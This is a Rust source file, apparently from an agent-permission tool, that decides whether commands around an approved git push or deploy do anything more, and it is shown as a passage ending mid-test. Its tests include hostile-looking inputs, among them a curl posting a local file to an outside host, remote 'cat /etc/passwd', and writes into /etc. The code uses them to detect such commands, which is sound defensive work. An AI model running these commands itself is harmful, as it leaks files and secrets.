//! What a command does besides its production step. An "Always allow" on a production step (a push
//! to main, a deploy) covers that step alone: every other part must be one that "Ask only when
//! risky" runs without a card, whatever the bot's setting is. So `git add -A && git commit -m x &&
//! git push origin main` is one covered step and two harmless ones, and a `curl` that posts
//! something next to the push is not covered.
//!
//! It fails closed: a line that can't be split into its parts, or a step written in a way that can
//! run something else (`git push --receive-pack=…`, `docker compose exec`, `ssh -o ProxyCommand=…`,
//! a push to an address instead of a remote), isn't covered.

use super::*;
use crate::mcp::prod_floor::only_destroys;
use std::cell::{Cell, RefCell};

/// Whether one program with its arguments (quotes removed) is a production step by itself: `None`
/// when it isn't, `Ok` when its kind is one the card names, else its own card's sentence. Called for
/// each program in order, so it can follow a `git switch`.
pub type Floored = dyn Fn(&[&str], Runs) -> Option<Result<(), String>>;

/// Where a program runs.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Runs<'a> {
    /// On this computer, in this folder; `None` after a `cd` kwant can't follow.
    Here(Option<&'a Path>),
    /// On another machine.
    Elsewhere,
}

/// Why a command whose parts can't be told apart isn't covered.
pub const UNREADABLE: &str = "kwant can't read every part of this command, so it may do more than this card says";

pub(super) struct Steps {
    floored: Box<Floored>,
    /// Why each other part would ask, in the command's order, each once.
    also: RefCell<Vec<String>>,
    /// The `NAME=value` words in front of the command being read: `NODE_ENV=production` can make it
    /// a step.
    set: RefCell<Vec<String>>,
    /// The ones that stand for longer: set by a command before it (`export NODE_ENV=production`) or
    /// for the shell around it (`NODE_ENV=production bash -c '…'`).
    kept: RefCell<Vec<String>>,
    /// A `cd` went where kwant can't follow, so [`Ctx::cwd`] isn't the folder anymore.
    lost: Cell<bool>,
    /// Which reading of the line this is, and which others it needs.
    pub(super) reading: Reading,
    pub(super) needs: Cell<Needs>,
}

/// A part that asks: noted when the parts are being listed (and the walk goes on, so that every
/// one is), an error otherwise.
pub(super) fn noted(judged: Verdict, steps: Option<&Steps>) -> Verdict {
    match (judged, steps) {
        (Err(why), Some(s)) => {
            s.note(why);
            Ok(())
        }
        (judged, _) => judged,
    }
}

/// Why each part of `command` other than its production steps would ask under "Ask only when
/// risky", run in `places`; empty when the steps are all it does. `light` as in [`classify_in`]
/// (claude's own shell); without it the stricter rules of [`classify`] hold (kwant's own shell).
/// `floored` is asked for afresh for each reading of the command.
pub fn beyond_steps(command: &str, places: &Places, light: bool, floored: &dyn Fn() -> Box<Floored>) -> Vec<String> {
    beyond_with(command, places, light, floored, &super::super::fetch_risk::system_resolve, cfg!(windows))
}

/// [`beyond_steps`] with the host name lookup and the system supplied (tests).
fn beyond_with(command: &str, places: &Places, light: bool, floored: &dyn Fn() -> Box<Floored>, resolve: &Resolver, windows: bool) -> Vec<String> {
    let read = |judge: &dyn Fn(&Steps) -> Verdict| {
        let mut steps = Steps::new(floored());
        let _ = noted(judge(&steps), Some(&steps));
        for reading in steps.needs.get().readings() {
            steps = Steps { reading, also: steps.also, ..Steps::new(floored()) };
            let _ = noted(judge(&steps), Some(&steps));
        }
        steps.also.into_inner()
    };
    let strict = read(&|s| match lex(command) {
        Ok(_) => check(command, &places.folder, windows, Some(s)),
        Err(_) => Err(UNREADABLE.into()),
    });
    if strict.is_empty() || !light {
        return strict;
    }
    read(&|s| check_light(command, places, resolve, 0, windows, Some(s)))
}

/// [`beyond_steps`] for a command another machine runs (`ssh host '…'`, an app's own shell tool),
/// where nothing is known about its files: only production steps, and words that do nothing by
/// themselves, are fine there.
pub fn remote_beyond(command: &str, floored: Box<Floored>) -> Vec<String> {
    let steps = Steps::new(floored);
    steps.remote(command);
    steps.also.into_inner()
}

/// Words of the shell's own that a command follows: read as a program's name, they would hide it.
const KEYWORDS: &[&str] = &["!", "if", "then", "elif", "else", "fi", "while", "until", "do", "done", "for", "case", "esac", "select", "function", "coproc"];

/// Words whose `NAME=value` stands for the commands after it too.
const KEEPS: &[&str] = &["export", "declare", "typeset", "readonly", "local"];

/// What a remote command may do around its step.
const REMOTE_QUIET: &[&str] = &["cd", "echo", "true", ":", "pwd", "sleep", "set"];

/// Deploy tools that do what their first words say. Not here: tools that run a script or another
/// command from their arguments (`lftp`, `cdk --app`, `curl`), which ask each time.
const TOOLS: &[&str] = &[
    "gh", "fly", "flyctl", "wrangler", "vercel", "netlify", "firebase", "railway", "kamal", "cap", "mina", "serverless", "sls",
    "sst", "amplify", "eb", "zappa", "heroku", "gcloud", "aws", "gsutil", "docker", "docker-compose", "podman", "kubectl", "oc",
    "helm", "terraform", "tofu", "terragrunt", "pulumi", "just", "task", "mage", "rake", "dropdb", "dropuser",
];

/// Words that make one of [`TOOLS`] run something else, here or there.
const RUNS_MORE: &[&str] = &["ssh", "scp", "exec", "run", "shell", "console", "attach", "sh", "bash", "--post-renderer", "--eval"];

impl Steps {
    fn new(floored: Box<Floored>) -> Self {
        Steps { floored, also: RefCell::default(), set: RefCell::default(), kept: RefCell::default(), lost: Cell::new(false), reading: Reading::default(), needs: Cell::default() }
    }

    fn note(&self, why: String) {
        let mut also = self.also.borrow_mut();
        if !also.contains(&why) {
            also.push(why);
        }
    }

    /// A new simple command starts, with the values set for it.
    pub(super) fn sets(&self, words: &[Word]) {
        let set: Vec<String> = words.iter().map(|w| w.text.clone()).take_while(|t| assignment(t).is_some()).collect();
        // Alone, or after one of these words, they stand for the commands after it too
        if set.len() == words.len() || words.first().is_some_and(|w| KEEPS.contains(&w.text.as_str())) {
            self.keep(words);
        }
        *self.set.borrow_mut() = set;
    }

    fn keep(&self, words: &[Word]) {
        self.kept.borrow_mut().extend(words.iter().filter(|w| assignment(&w.text).is_some()).map(|w| w.text.clone()));
    }

    /// A plain `cd` was followed to its folder. Not when the shell may look for it elsewhere, or when
    /// the folder it starts from wasn't known (`before`).
    pub(super) fn followed(&self, before: bool) {
        let elsewhere = self.kept.borrow().iter().chain(self.set.borrow().iter()).any(|s| s.starts_with("CDPATH="));
        self.lost.set(before || elsewhere);
    }

    pub(super) fn lost(&self) -> bool {
        self.lost.get()
    }

    /// Reads the text of a `bash -c`: what is set for that shell stands for all of it, and what is
    /// set in it ends with it.
    pub(super) fn inside(&self, read: impl FnOnce() -> Verdict) -> Verdict {
        let before = self.kept.borrow().clone();
        self.kept.borrow_mut().extend(self.set.borrow().iter().cloned());
        let judged = read();
        *self.kept.borrow_mut() = before;
        judged
    }

    /// Whether `words` are a production step the card names, and nothing more, run here. An error is
    /// a step of a kind it doesn't name.
    pub(super) fn covers(&self, words: &[Word], ctx: &Ctx) -> Result<bool, String> {
        self.step(words, Some(ctx))
    }

    fn runs<'c>(&self, ctx: Option<&'c Ctx>) -> Runs<'c> {
        ctx.map_or(Runs::Elsewhere, |c| Runs::Here((!self.lost.get()).then_some(c.cwd.as_path())))
    }

    /// `ctx`: where it runs on this computer; none on another machine.
    fn step(&self, words: &[Word], ctx: Option<&Ctx>) -> Result<bool, String> {
        let text: Vec<&str> = words.iter().map(|w| w.text.as_str()).collect();
        let remote = ctx.is_none();
        // A `cd` too starts where the line is, which may be where it stays
        let runs = self.runs(ctx);
        // By its path too, and behind another program (`command export NAME=value`)
        match text.first().map(|t| t.rsplit('/').next().unwrap_or(t)) {
            Some("env") => self.set.borrow_mut().extend(text.iter().filter(|t| assignment(t).is_some()).map(|t| t.to_string())),
            Some(name) if KEEPS.contains(&name) => self.keep(words),
            // Until `simple_command` has followed it
            Some("cd" | "pushd" | "popd") => self.lost.set(true),
            _ => {}
        }
        let set = [self.kept.borrow().clone(), self.set.borrow().clone()].concat();
        // Always asked, also for what turns out harmless: `git switch main` moves the next push
        let floored = (self.floored)(&[&set.iter().map(String::as_str).collect::<Vec<_>>()[..], &text[..]].concat(), runs).transpose()?.is_some();
        let Some((cmd, args)) = words.split_first() else { return Ok(false) };
        if KEYWORDS.contains(&cmd.text.as_str()) {
            return Err(UNREADABLE.into());
        }
        if cmd.glob || cmd.tilde || cmd.escaped {
            return Ok(false);
        }
        let name = match cmd.text.rsplit_once('/') {
            None => cmd.text.as_str(),
            Some((_, base)) if SYSTEM_BIN.iter().any(|d| cmd.text.strip_prefix(d) == Some(base)) => base,
            // Another program of that name
            Some(_) => return Ok(false),
        };
        let inside = |args: &[Word]| ctx.is_none_or(|c| all_paths_inside(args, &Ctx { reading: false, ..c.clone() }).is_ok());
        Ok(match name {
            "git" => floored && self.push(args, ctx)?,
            "rm" | "shred" | "unlink" => self.delete(name, args, ctx),
            "ssh" => !remote && self.ssh(args),
            "scp" | "rsync" => floored && !remote && copies_out(name, args, &inside),
            // The usual rules don't know these, so what isn't surely the step alone asks
            "mariadb" if floored => match database(name, args) && inside(args) {
                true => true,
                false => return Err(UNREADABLE.into()),
            },
            "pgcli" | "lftp" if floored => return Err(UNREADABLE.into()),
            "turso" if floored => match args {
                [db, shell, name, sql] if db.text == "db" && shell.text == "shell" && !name.text.starts_with('-') && only_destroys(&sql.text) => true,
                _ => return Err(UNREADABLE.into()),
            },
            "psql" | "mysql" | "sqlite3" | "sqlite" | "duckdb" | "redis-cli" => floored && database(name, args) && inside(args),
            // It can send files along, and there nothing is known about them
            "gh" if remote => false,
            _ if TOOLS.contains(&name) => floored && tool(name, args) && inside(args) && outward_arg(args).is_none(),
            // A script named for it (`./deploy.sh`, `make deploy`) runs by the usual rules here
            _ => false,
        })
    }

    /// `git push` to a remote by its name, each branch it names a production step by itself: a
    /// second branch in the same push asks by itself too, and so does `main` beside a tag on a card
    /// that names only the tag's release.
    fn push(&self, args: &[Word], ctx: Option<&Ctx>) -> Result<bool, String> {
        let mut i = 0;
        while args.get(i).is_some_and(|a| a.text == "-C") {
            let Some(dir) = args.get(i + 1) else { return Ok(false) };
            if !ctx.is_some_and(|c| path_inside(dir, c).is_ok()) {
                return Ok(false);
            }
            i += 2;
        }
        if args.get(i).is_none_or(|a| a.text != "push") {
            return Ok(false);
        }
        // With its `-C`s: each branch is asked about in the folder the push runs in
        let mut flags: Vec<&str> = ["git"].into_iter().chain(args[..=i].iter().map(|a| a.text.as_str())).collect();
        let mut names: Vec<&str> = Vec::new();
        for a in &args[i + 1..] {
            let t = a.text.as_str();
            if a.glob || a.tilde {
                return Ok(false);
            }
            if !t.starts_with('-') {
                names.push(t);
                continue;
            }
            const LONG: &[&str] = &[
                "--set-upstream", "--quiet", "--verbose", "--progress", "--no-progress", "--porcelain", "--atomic", "--no-atomic", "--no-verify",
                "--verify", "--tags", "--follow-tags", "--no-follow-tags", "--all", "--branches", "--mirror", "--prune", "--force",
                "--force-if-includes", "--force-with-lease", "--delete", "--dry-run", "--thin", "--no-thin",
            ];
            let short = t.len() > 1 && !t.starts_with("--") && t[1..].chars().all(|c| "ufdqvn46".contains(c));
            if !short && !LONG.contains(&t) && !t.starts_with("--force-with-lease=") {
                return Ok(false);
            }
            flags.push(t);
        }
        // More than the branch on the card: every branch, or its tags (a step the card has to name)
        if flags.iter().any(|f| matches!(*f, "--all" | "--branches" | "--mirror" | "--prune")) {
            return Err(UNREADABLE.into());
        }
        if flags.contains(&"--follow-tags") {
            (self.floored)(&["git", "push", "--tags"], self.runs(ctx)).transpose()?;
        }
        let Some((remote, refs)) = names.split_first() else { return Ok(true) };
        let plain = !remote.starts_with('.') && remote.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.'));
        // `--tags` beside a branch is a second step, as a tag's name is
        flags.retain(|f| *f != "--tags");
        for r in refs {
            if (self.floored)(&[&flags[..], &[*remote, *r]].concat(), self.runs(ctx)).transpose()?.is_none() {
                return Ok(false);
            }
        }
        Ok(plain)
    }

    /// Each thing a delete names is a production step, or one the usual rules let go.
    fn delete(&self, name: &str, args: &[Word], ctx: Option<&Ctx>) -> bool {
        let flags: Vec<&Word> = args.iter().filter(|a| a.text.starts_with('-') && a.text != "--").collect();
        let mut any = false;
        for target in args.iter().filter(|a| !a.text.starts_with('-')) {
            let words: Vec<&str> = [name].into_iter().chain(flags.iter().map(|f| f.text.as_str())).chain([target.text.as_str()]).collect();
            if matches!((self.floored)(&words, self.runs(ctx)), Some(Ok(()))) {
                any = true;
                continue;
            }
            let one: Vec<Word> = flags.iter().map(|f| (*f).clone()).chain([target.clone()]).collect();
            let goes = |c: &Ctx| match name {
                "rm" => super::rm(&one, c).is_ok(),
                _ => all_paths_inside(&one, c).is_ok(),
            };
            if !ctx.is_some_and(goes) {
                return false;
            }
        }
        any
    }

    /// `ssh [plain options] host '…'` whose remote command has a step in it. Every other part there
    /// that isn't quiet is noted, so the command still asks and its card names that part.
    fn ssh(&self, args: &[Word]) -> bool {
        let Some(i) = ssh_options(args) else { return false };
        let Some((host, rest)) = args.get(i..).and_then(|a| a.split_first()) else { return false };
        if host.glob || host.tilde || rest.is_empty() {
            return false;
        }
        let command = rest.iter().map(|w| w.text.as_str()).collect::<Vec<_>>().join(" ");
        self.remote(&command)
    }

    /// Notes every part of a remote command that is neither a step the card names nor quiet; true
    /// when it has a step.
    fn remote(&self, command: &str) -> bool {
        let Ok(toks) = lex(command) else {
            self.note(UNREADABLE.into());
            return false;
        };
        let mut any = false;
        let mut toks = toks.into_iter();
        let mut simple: Vec<Word> = Vec::new();
        loop {
            match toks.next() {
                Some(Tok::Word(w)) => simple.push(w),
                Some(Tok::Dup) => {}
                Some(Tok::Redirect) => match toks.next() {
                    Some(Tok::Word(file)) if file.text == "/dev/null" => {}
                    _ => self.note("it writes or reads a file on another computer".into()),
                },
                end => {
                    if let Some(first) = simple.first() {
                        match self.step(&simple, None) {
                            Ok(true) => any = true,
                            Err(why) => {
                                any = true;
                                self.note(why);
                            }
                            Ok(false) if REMOTE_QUIET.contains(&first.text.as_str()) => {}
                            // Named by its program, never by a value set in front of it
                            Ok(false) => self.note(match simple.iter().find(|w| assignment(&w.text).is_none()) {
                                Some(w) => format!("`{}` runs on another computer", w.text.chars().take(60).collect::<String>()),
                                None => "it sets a variable on another computer".into(),
                            }),
                        }
                    }
                    simple.clear();
                    if end.is_none() {
                        return any;
                    }
                }
            }
        }
    }
}

/// Where `ssh`'s (and `scp`'s) options end, or `None` for one that can run a command or forward
/// something.
fn ssh_options(args: &[Word]) -> Option<usize> {
    const KEYS: &[&str] = &["batchmode", "connecttimeout", "stricthostkeychecking", "serveraliveinterval", "serveralivecountmax", "loglevel", "identitiesonly", "port", "user"];
    let mut i = 0;
    while let Some(a) = args.get(i).filter(|a| a.text.starts_with('-')) {
        match a.text.as_str() {
            "-p" | "-P" | "-i" | "-l" => i += 2,
            "-o" => {
                let key = args.get(i + 1)?.text.split(['=', ' ']).next()?.to_ascii_lowercase();
                if !KEYS.contains(&key.as_str()) {
                    return None;
                }
                i += 2;
            }
            t if t.len() > 1 && t[1..].chars().all(|c| "TtqCvr46".contains(c)) => i += 1,
            _ => return None,
        }
    }
    Some(i)
}

/// `scp`/`rsync` sending files of the bot's own folders to one place on another machine.
fn copies_out(name: &str, args: &[Word], inside: &dyn Fn(&[Word]) -> bool) -> bool {
    let mut files: Vec<Word> = Vec::new();
    if name == "scp" {
        let Some(i) = ssh_options(args) else { return false };
        files.extend_from_slice(&args[i.min(args.len())..]);
    } else {
        const LONG: &[&str] = &["--archive", "--compress", "--delete", "--delete-after", "--delete-before", "--progress", "--stats", "--partial", "--checksum", "--human-readable", "--verbose", "--quiet", "--recursive", "--itemize-changes"];
        let mut it = args.iter();
        while let Some(a) = it.next() {
            let t = a.text.as_str();
            let ok = match t {
                "-e" | "--rsh" => it.next().is_some_and(|v| plain_ssh(&v.text)),
                "--exclude" | "--include" => it.next().is_some(),
                _ if !t.starts_with('-') => {
                    files.push(a.clone());
                    true
                }
                _ if t.starts_with("--") => LONG.contains(&t) || t.starts_with("--exclude=") || t.starts_with("--include="),
                _ => t.len() > 1 && t[1..].chars().all(|c| "avzrlptgoDuhPcqn".contains(c)),
            };
            if !ok {
                return false;
            }
        }
    }
    let Some((_to, from)) = files.split_last() else { return false };
    // A source with a `:` is on another machine
    !from.is_empty() && from.iter().all(|f| !f.text.contains(':') && !f.text.starts_with('-')) && inside(from)
}

fn plain_ssh(text: &str) -> bool {
    let words: Vec<Word> = text.split_whitespace().map(|t| Word { text: t.to_string(), ..Word::default() }).collect();
    words.first().is_some_and(|w| w.text == "ssh") && ssh_options(&words[1..]) == Some(words.len() - 1)
}

/// Whether a database client only signs in and runs statements that are the step themselves. Any
/// option not listed here can read more statements, write a file or run a program (`psql -f x.sql`,
/// `psql -o '|x'`, `sqlite3 -init x.sql`).
fn database(name: &str, args: &[Word]) -> bool {
    // Options with a value, options without one, options with a statement, and names before the statements
    let (values, bare, sql, names): (&[&str], &[&str], &[&str], usize) = match name {
        "psql" => (
            &["-h", "--host", "-p", "--port", "-U", "--username", "-d", "--dbname"],
            &["-q", "--quiet", "-X", "--no-psqlrc", "-1", "--single-transaction", "-w", "--no-password", "-t", "-A", "-tA", "-At"],
            &["-c", "--command", "-tc", "-qc", "-Xc", "-tAc", "-Atc", "-qtAc"],
            2,
        ),
        "mysql" | "mariadb" => (&["-h", "--host", "-P", "--port", "-u", "--user", "-D", "--database"], &["-p", "-q", "-s", "-N", "-B", "--batch", "--silent"], &["-e", "--execute"], 1),
        "duckdb" => (&[], &["-bail", "-batch", "-echo"], &["-c"], 1),
        "redis-cli" => (&["-h", "-p", "-a", "-n", "-u", "--user", "--pass"], &["--tls", "--no-auth-warning"], &[], 0),
        _ => (&[], &["-bail", "-batch", "-echo"], &[], 1),
    };
    let plain = |t: &str| !t.is_empty() && !t.contains(char::is_whitespace) && !t.starts_with('-');
    let (mut others, mut statements): (Vec<&str>, Vec<&str>) = (Vec::new(), Vec::new());
    let mut it = args.iter();
    while let Some(a) = it.next() {
        let t = a.text.as_str();
        if a.glob || a.tilde {
            return false;
        }
        let long = t.split_once('=').filter(|(k, _)| k.starts_with("--"));
        let ok = match long {
            // Stops at the first error
            _ if name == "psql" && matches!(t, "-v" | "--set" | "--variable") => it.next().is_some_and(|v| matches!(v.text.as_str(), "ON_ERROR_STOP=1" | "ON_ERROR_STOP=on")),
            _ if name == "psql" && t == "-vON_ERROR_STOP=1" => true,
            _ if values.contains(&t) => it.next().is_some_and(|v| plain(&v.text)),
            _ if sql.contains(&t) => it.next().is_some_and(|v| {
                statements.push(&v.text);
                true
            }),
            Some((k, v)) if sql.contains(&k) => {
                statements.push(v);
                true
            }
            Some((k, v)) => (values.contains(&k) || (names == 1 && k == "--password")) && plain(v),
            None if !t.starts_with('-') => {
                others.push(t);
                true
            }
            None => bare.contains(&t) || (matches!(name, "mysql" | "mariadb") && ["-p", "-u", "-h", "-P"].iter().any(|k| t.starts_with(k))),
        };
        if !ok {
            return false;
        }
    }
    if name == "redis-cli" {
        let words = others.join(" ").to_ascii_lowercase();
        return matches!(words.strip_suffix(" async").or(words.strip_suffix(" sync")).unwrap_or(&words), "flushall" | "flushdb");
    }
    let (names, more) = others.split_at(names.min(others.len()));
    if matches!(name, "sqlite3" | "sqlite" | "duckdb") {
        statements.extend(more);
    } else if !more.is_empty() {
        return false;
    }
    names.iter().all(|n| plain(n)) && !statements.is_empty() && statements.iter().all(|s| only_destroys(s))
}

/// `wrangler d1 execute <database> --command '…'`, with nothing but the step in its statements.
fn d1(args: &[Word]) -> bool {
    let (mut names, mut statements) = (0, 0);
    let mut it = args.iter();
    while let Some(a) = it.next() {
        let ok = match a.text.as_str() {
            "--remote" | "--local" | "--yes" | "-y" | "--json" => true,
            "--env" | "-e" => it.next().is_some_and(|v| !v.text.starts_with('-')),
            "--command" => {
                statements += 1;
                it.next().is_some_and(|v| only_destroys(&v.text))
            }
            t => {
                names += 1;
                !t.starts_with('-')
            }
        };
        if !ok {
            return false;
        }
    }
    names == 1 && statements == 1
}

/// Whether a deploy tool's own words are the step: nothing in them runs another command.
fn tool(name: &str, args: &[Word]) -> bool {
    if args.iter().any(|a| a.glob) {
        return false;
    }
    let words: Vec<&str> = args.iter().map(|a| a.text.as_str()).filter(|t| !t.starts_with('-')).collect();
    let verb = words.get(1).copied().unwrap_or("");
    match name {
        "gh" => matches!((words.first().copied().unwrap_or(""), verb), ("pr", "merge") | ("workflow", "run") | ("release", "create" | "delete") | ("repo", "delete")),
        "wrangler" if words.first() == Some(&"d1") && verb == "execute" => args.len() > 2 && args[0].text == "d1" && args[1].text == "execute" && d1(&args[2..]),
        "gcloud" => verb == "deploy",
        "aws" => matches!(verb, "deploy" | "update-service" | "update-function-code" | "rb" | "rm") || verb.starts_with("delete-") || verb.starts_with("terminate-"),
        _ => !args.iter().any(|a| RUNS_MORE.contains(&a.text.split('=').next().unwrap_or(""))),
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::mcp::prod_floor::{self, DevCtx, FloorKind};

    const ALL: &[FloorKind] =
        &[FloorKind::PushMain, FloorKind::ForcePush, FloorKind::DeleteRef, FloorKind::Deploy, FloorKind::DeployMigration, FloorKind::Destructive, FloorKind::ProdKey];

    /// As for a card that names these kinds of step.
    fn finder(named: &[FloorKind]) -> Box<Floored> {
        finder_at("", named, &[None])
    }

    /// The same for `command`, with the branches of the folders a push may run in: the bot's own first,
    /// then the one of `app` in it (the same repository when there is none).
    fn finder_at(command: &str, named: &[FloorKind], heads: &[Option<&str>]) -> Box<Floored> {
        let heads: Vec<Option<String>> = heads.iter().map(|h| h.map(String::from)).collect();
        let ctx = DevCtx { branch: "main".into(), head_branch: heads[0].clone(), ..DevCtx::default() };
        let (own, app) = (heads[0].clone(), heads[heads.len() - 1].clone());
        let branch_at = move |dir: &Path| if dir.components().any(|c| c.as_os_str() == "app") { app.clone() } else { own.clone() };
        prod_floor::step_finder(ctx, heads, true, named.to_vec(), prod_floor::chained(command), branch_at)
    }

    fn beyond(command: &str, light: bool) -> Vec<String> {
        beyond_named(command, light, ALL)
    }

    fn beyond_named(command: &str, light: bool, named: &[FloorKind]) -> Vec<String> {
        beyond_at(command, light, named, &[None])
    }

    fn beyond_at(command: &str, light: bool, named: &[FloorKind], heads: &[Option<&str>]) -> Vec<String> {
        let dir = tempfile::tempdir().unwrap();
        let folder = dir.path().canonicalize().unwrap();
        std::fs::create_dir_all(folder.join("app/data")).unwrap();
        let no_lookup = |_: &str, _: u16| None;
        beyond_with(command, &Places::around(&folder), light, &|| finder_at(command, named, heads), &no_lookup, false)
    }

    /// The line bots write all day stays one step, in both shells.
    #[test]
    fn a_production_step_among_harmless_ones_is_all_there_is() {
        for command in [
            "git push origin main",
            "git push -u origin main 2>&1 | tail -3",
            "git add -A && git commit -m x && git push origin main",
            "cd app && git status; git push origin HEAD:main",
            "git switch main && git merge --ff-only next && git push",
            "timeout 60 git push origin main",
            "git push --force-with-lease origin main",
            "git push origin main && ./deploy.sh",
            "fly deploy && echo done",
            "rm -rf app/data notes.txt",
        ] {
            for light in [true, false] {
                assert_eq!(beyond(command, light), Vec::<String>::new(), "{command} (light: {light})");
            }
        }
        for command in [
            "bash -c 'git add -A && git push origin main'",
            "ssh -o BatchMode=yes deploy@app.example.com 'cd /srv/app && docker compose up -d'",
            "rsync -az --delete app/ deploy@app.example.com:/srv/app",
            "psql postgres://db.example.com/demo -c 'TRUNCATE demo'",
            "gh pr merge 12 --squash",
        ] {
            assert_eq!(beyond(command, true), Vec::<String>::new(), "{command}");
        }
    }

    /// A second step that would ask by itself is found wherever it stands.
    #[test]
    fn a_second_step_that_asks_by_itself_is_named() {
        let post = "curl -s -X POST -d @notes.txt https://example.com/hook";
        for command in [
            format!("git push origin main && {post}"),
            format!("{post} && git push origin main"),
            format!("git push origin main; {post}"),
            format!("git push origin main | {post}"),
            format!("git push origin main & {post}"),
            format!("bash -c 'git push origin main; {post}'"),
            format!("git add -A && git commit -m x && git push origin main && {post}"),
        ] {
            for light in [true, false] {
                let also = beyond(&command, light);
                assert!(!also.is_empty(), "{command} (light: {light})");
            }
            assert!(beyond(&command, true).iter().any(|w| w.contains("curl")), "{command}: {:?}", beyond(&command, true));
        }
        // Every one is named, not only the first
        let two = beyond(&format!("git push origin main && {post} && cp notes.txt /etc/lab-note"), true);
        assert_eq!(two.len(), 2, "{two:?}");
        for command in [
            "git push origin main > /etc/lab-note",
            "git push origin main && cp notes.txt /etc/lab-note",
            "git push origin main && git push origin feature",
            "git push origin main feature",
            "git switch feature && git push; git push origin main",
            "git push origin main && LANG=C git switch next && git push",
            "git push origin main && env HUSKY=0 git checkout -b next && git push -u origin HEAD",
            "git push origin main && /usr/bin/git switch next && git push",
            "git push origin main && git branch -m next && git push",
            "git push origin main && git symbolic-ref HEAD refs/heads/next && git push -u origin HEAD",
            "rm -rf app/data /etc/lab",
            "ssh deploy@app.example.com 'docker compose up -d; cat /etc/passwd'",
            "ssh deploy@app.example.com 'docker compose up -d > /etc/lab'",
        ] {
            for light in [true, false] {
                assert!(!beyond(command, light).is_empty(), "{command} (light: {light})");
            }
        }
    }

    /// A push that names no branch is judged by the branch of the folder it runs in: restoring a
    /// file doesn't change it, and a switch counts for its own folder only.
    #[test]
    fn a_bare_push_goes_where_its_own_folder_is() {
        let (main, next) = (Some("main"), Some("next"));
        for (command, heads) in [
            ("git push origin main && git checkout -b next && git checkout -- notes.txt && git push -u origin HEAD", &[main][..]),
            ("git checkout -b next && git checkout main -- notes.txt && git push; git push origin main", &[main]),
            ("git checkout -b next && git checkout - -- notes.txt && git push; git push origin main", &[main]),
            ("git push origin main && git checkout -b next && cd app && git push", &[main]),
            // Two folders: the second is on `next`
            ("git push origin main && cd app && git checkout -- notes.txt && git push", &[main, next]),
            ("git switch main && git push && cd app && git push", &[main, next]),
            // The bot's own folder is on `next`, and only the other one is switched
            ("git -C app switch main && git push; git push origin main", &[next, main]),
            ("git switch main && git push && git -C app push", &[main, next]),
            ("git switch main && git push && git -C . switch next && git push", &[main]),
        ] {
            for light in [true, false] {
                assert!(!beyond_at(command, light, ALL, heads).is_empty(), "{command} (light: {light})");
            }
        }
        for (command, heads) in [
            ("git checkout -- notes.txt && git push", &[main][..]),
            ("git switch main && git checkout -- notes.txt && git push", &[next]),
            ("cd app && git switch main && git merge --ff-only next && git push", &[next]),
            ("cd app && git status && cd .. && git push", &[main]),
            ("git switch main && cd app && git push origin main", &[next]),
        ] {
            for light in [true, false] {
                assert_eq!(beyond_at(command, light, ALL, heads), Vec::<String>::new(), "{command} (light: {light})");
            }
        }
    }

    /// What stands beside the step is judged as if it stood alone, by all the rules of "Ask only when
    /// risky".
    #[test]
    fn what_stands_beside_a_step_asks_as_it_does_alone() {
        let push = "git push origin main";
        for other in [
            "gem update",
            "gem update --system",
            "env gem update",
            "caffeinate gem update",
            "npm install --location=global typescript",
            "cargo binstall ripgrep",
            "go run example.com/x@latest",
            "easy_install flask",
            "mariadb -e 'select 1'",
            "curl -H 'Token: abc' https://example.com",
            "unlink /etc/lab-note",
            "bash -c 'gem update'",
        ] {
            for command in [format!("{push} && {other}"), format!("{other} && {push}"), format!("cd app && {push}; {other}"), format!("bash -c '{push}' && {other}")] {
                for light in [true, false] {
                    assert!(!beyond(&command, light).is_empty(), "{command} (light: {light})");
                }
            }
        }
        for other in ["npm test", "gem list", "git add -A && git commit -m 'a; b'", "cd app && npm run build && cd ..", "NODE_ENV=test npm run build"] {
            assert_eq!(beyond(&format!("{other} && {push}"), true), Vec::<String>::new(), "{other}");
        }
    }

    /// git takes a switch in many spellings, and each moves the push after it.
    #[test]
    fn every_spelling_of_a_switch_moves_the_next_push() {
        for switch in [
            "git checkout -bnext", "git checkout -Bnext", "git checkout -qbnext", "git checkout -tb next", "git checkout --orphan=next", "git checkout --orph next",
            "git switch -cnext", "git switch -Cnext", "git switch -qcnext", "git switch --create=next", "git switch --cre next", "git switch --force-create=next",
            "git switch --force-c next", "git switch --orphan=next",
            // Where these go isn't in the line
            "git switch -", "git switch --detach", "git switch --det", "git switch -d", "git checkout --detach", "git checkout -d", "git checkout -", "git checkout HEAD~1",
            "git checkout -t origin/next", "git checkout next --",
            // These may switch nothing
            "git checkout -p main", "git checkout --pat main", "git switch --help main", "git --version switch main",
            // Not a switch, and the branch in front is another one after it
            "git branch --mov next", "git branch --set-upstream-to=origin/next", "git worktree add app next",
        ] {
            for command in [format!("{switch} && git push"), format!("git push && {switch} && git push -u origin HEAD"), format!("{switch} && cd app && git push")] {
                for light in [true, false] {
                    assert!(!beyond_at(&command, light, ALL, &[Some("main")]).is_empty(), "{command} (light: {light})");
                }
            }
        }
        for command in ["git switch -q main && git push", "git checkout -qB main && git push", "git switch --create=main && git push", "git switch - && git switch main && git push", "git switch -cnext && git push origin main"] {
            assert_eq!(beyond_at(command, true, ALL, &[Some("next")]), Vec::<String>::new(), "{command}");
        }
        // What follows the last push moves none, so the bot's own folder needs no branch
        for after in [" 2>&1", " 2>&1 | tail -5", "; echo done", "; echo \"pushed\"", " || echo 'not pushed'", " & cd app"] {
            assert_eq!(beyond_at(&format!("cd app && git push{after}"), true, ALL, &[None, Some("main")]), Vec::<String>::new(), "{after}");
        }
        for after in ["; cd ..; git push", "; cd ..; git pu\"sh\"", "; cd ..; git pu\\\nsh", "; P=push; cd ..; git $P", "; cd ..; git pu{sh,}"] {
            assert!(!beyond_at(&format!("cd app && git push{after}"), true, ALL, &[None, Some("main")]).is_empty(), "{after}");
        }
        // Only when the switch worked
        assert!(!beyond_at("git switch main; git push", true, ALL, &[Some("next")]).is_empty());
        // A shell of its own that went to another folder
        assert!(!beyond_at("bash -c 'cd app && git switch main' && git push", true, ALL, &[Some("next"), Some("next")]).is_empty());
        assert!(!beyond_at("cd app && bash -c 'git push'", true, ALL, &[Some("main"), Some("next")]).is_empty());
    }

    /// The answer for main covers main: no tags, and not every branch.
    #[test]
    fn a_push_of_more_than_its_branch_is_not_covered() {
        for command in ["git push --follow-tags origin main", "git push --follow-tags", "git push --all", "git push --branches origin", "git push --mirror", "git push origin main; git push --all"] {
